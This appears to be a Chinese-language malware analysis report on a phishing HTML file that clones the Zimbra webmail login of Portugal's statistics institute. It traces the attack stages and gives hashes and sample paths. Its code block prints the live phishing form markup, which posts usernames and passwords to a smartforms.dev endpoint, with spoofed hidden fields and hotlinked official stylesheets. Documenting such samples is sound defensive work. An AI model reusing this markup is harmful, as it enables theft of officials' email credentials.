# [sample] Web 2025-02 葡萄牙国家统计局 Zimbra 邮箱高仿钓鱼页（直链官网 CSS + 滥用 smartforms[.]dev 无服务表单外传实样）

* **攻击类型**：Web 凭据钓鱼（Credential Phishing）· 政务机构 Zimbra Webmail 高保真界面克隆 + 热链官网 CSS 样式表与无服务 SaaS 表单端点外传
* **活跃时间与地区**：首次捕获于 2025-02-02（来源池 `live_malwarebazaar`）；冒充目标为葡萄牙国家统计局（Instituto Nacional de Estatística，INE，`ine.pt`）公务邮箱门户；单样本文件大小 `12,939` 字节
* **涉事软件与样本**：
  * **原始交付文件名与标题**：`Zimbra ine.pt.htm`（`<title>`：`Zimbra Web Client Sign In`）
  * **恶意家族**：`Zimbra-SmartForms-Phish`
  * **冒充目标机构与系统**：葡萄牙国家统计局（INE）Zimbra Collaboration Suite Web Client
  * **热链官方静态资源**：`hxxps://webmail[.]ext[.]ine[.]pt/css/common,login,zhtml,skin[.]css?skin=harmony&v=230707040730`、`hxxps://webmail[.]ext[.]ine[.]pt/img/logo/favicon[.]ico`
  * **凭据外传端点（无服务表单 SaaS）**：`hxxps://smartforms[.]dev/submit/679ba4055b45507342a0c581`
  * **关联父级事件**：`[APT] UNC1151架设高仿Webmail与社媒安全告警登录框窃取东欧政军凭据`
  * **SHA-256**：`f138eca5b9977d5a7e3f2766eacc96b0e6da208c19b89721b39cb6b693485bfd`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/Zimbra-SmartForms-Phish_f138eca5b997_f138eca5b9977d5a7e3f2766eacc96b0e6da208c19b89721b39cb6b693485bfd.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/Zimbra-SmartForms-Phish_f138eca5b9977d5a.htm`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：高仿 Webmail 离线附件投递与官网样式热链加载

* **行为序列与强迫交互**：
  1. 攻击者以政务邮箱异常、配额或系统升级通知为掩护，向目标人员发送离线 HTML 附件 `Zimbra ine.pt.htm`。
  2. 受害者在浏览器中打开该附件时，页面 `<head>` 直接热链葡萄牙国家统计局真实邮件服务器的样式表 `hxxps://webmail[.]ext[.]ine[.]pt/css/common,login,zhtml,skin[.]css?skin=harmony&v=230707040730` 及网站图标 `favicon.ico`，并完整保留官方 `login.jsp` 的 DOM 结构、Harmony 皮肤脚本 `ZmSkin` 与 Synacor 版权注释，在线渲染时可实现与官方门户几乎一致的视觉复刻。
* **真实诱骗原话 / 界面文案**：原文未披露投递邮件正文具体话术；浏览器标签页标题显示 `"Zimbra Web Client Sign In"`（Zimbra Web 客户端登录）。

#### 阶段 2：Zimbra 登录窗体呈现与密码框自动聚焦

* **行为序列与强迫交互**：
  1. 页面 `<body onload="onLoad();">` 渲染出完整的 Zimbra Web Client 登录界面，包含 `Username`、`Password` 输入框、`Stay signed in` 复选框、`Sign In` 提交按钮，以及 `Version` 版本选择下拉框和 `What’s This?` 帮助说明气泡。
  2. 内联脚本 `onLoad()` 判断若 `loginForm.username.value` 非空则直接将光标聚焦至密码输入框（`loginForm.password.focus()`），否则聚焦用户名输入框，降低受害者操作阻力。
* **真实诱骗原话 / 界面文案**：

> **【高仿 Zimbra Web Client 登录界面文案】**
> * 品牌与窗口标识：`"Zimbra"` / `"Web Client"`
> * 表单字段与按钮：`"Username:"`（用户名）/ `"Password:"`（密码）/ `"Stay signed in"`（保持登录状态）/ `"Sign In"`（登录）
> * 客户端版本与说明：`"Version:"`（版本：`Default`、`Advanced (Ajax)`、`Standard (HTML)`、`Mobile`）/ `"What’s This?"`（这是什么？）
> * 底部版权声明：`"Zimbra :: the leader in open source messaging and collaboration :: Blog - Wiki - Forums"` 与 `'Copyright © 2005-2023 Synacor, Inc. All rights reserved. "Zimbra" is a registered trademark of Synacor, Inc.'`（版权所有 © 2005-2023 Synacor, Inc. 保留所有权利。“Zimbra”是 Synacor, Inc. 的注册商标。）

![阶段 2 实景（本机实拍，SHA-256 前缀 f138eca5b997）：脱机浏览器中因无法连接外部官网样式表而退化为无 CSS 纯排版形态，仍完整呈现 Zimbra 链接、Web Client 标题、Username 与 Password 输入框、"Stay signed in" 复选框、"Sign In" 按钮、Version 版本下拉框及底部 Synacor 版权行](../../assets/samples/web/f138eca5b997_offline_browser.png)

#### 阶段 3：凭据提交至无服务表单平台 `smartforms[.]dev`

* **行为序列与强迫交互**：
  1. 受害者键入公务邮箱账号密码并点击 `Sign In` 后，表单携带着伪造的隐藏字段 `loginOp=login` 与 `login_csrf=7e0e42fa-5eec-4a27-9b33-86d8e2fdbf30`，通过 HTTPS POST 直接将数据发送至第三方无服务表单托管平台端点 `hxxps://smartforms[.]dev/submit/679ba4055b45507342a0c581`。
  2. 攻击者无需部署自有服务器或注册高风险新域名即可完成政企邮箱凭据的静默回收。
* **真实诱骗原话 / 界面文案**：本阶段无额外新增诱骗文案。

---

### 真实样本静态逆向与代码对抗特征

* **官网资源热链与无服务 SaaS 外传分离**：页面头部直接引用目标单位官网的 `skin.css` 与 `favicon.ico` 以保证在线像素级逼真度，而核心 `<form>` 的 `action` 属性则指向第三方无服务表单 API `smartforms[.]dev`，同时保留官方隐藏字段迷惑人工审查：

```html
<title>Zimbra Web Client Sign In</title>
...
<link rel="stylesheet" type="text/css" href="https://webmail.ext.ine.pt/css/common,login,zhtml,skin.css?skin=harmony&v=230707040730">
<link rel="SHORTCUT ICON" href="https://webmail.ext.ine.pt/img/logo/favicon.ico">
...
<form method="post" name="loginForm" action="https://smartforms.dev/submit/679ba4055b45507342a0c581" accept-charset="UTF-8">
    <input type="hidden" name="loginOp" value="login">
    <input type="hidden" name="login_csrf" value="7e0e42fa-5eec-4a27-9b33-86d8e2fdbf30">
```

* **原生脚本完整移植与焦点优化**：完整保留官方 `ZmSkin` 对象、`clientChange()`、`showWhatsThis()`、`forgotPassword()` 以及 `onLoad()` 中的 `totpcode` 兼容判断分支与自动聚焦逻辑：

```javascript
function onLoad() {
    var loginForm = document.loginForm;
    if (loginForm.username) {
        if (loginForm.username.value != "") {
            loginForm.password.focus(); //if username set, focus on password
        }
        else {
            loginForm.username.focus();
        }
    }
    clientChange("preferred");
    if (false && loginForm.totpcode) {
        loginForm.totpcode.focus();
    }
}
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无（本篇为基于本地在野捕获实样字节级逆向的独立样本分析档案，样本来源池为 `live_malwarebazaar`）
* **真实下载样本**：
  * `MalwareBazaar` 捕获实样（`live_malwarebazaar`，`2025-02-02`）｜完整 SHA-256：`f138eca5b9977d5a7e3f2766eacc96b0e6da208c19b89721b39cb6b693485bfd`
  * 本地归档路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/Zimbra-SmartForms-Phish_f138eca5b997_f138eca5b9977d5a7e3f2766eacc96b0e6da208c19b89721b39cb6b693485bfd.zip`
  * 本地解包载荷路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/Zimbra-SmartForms-Phish_f138eca5b9977d5a.htm`
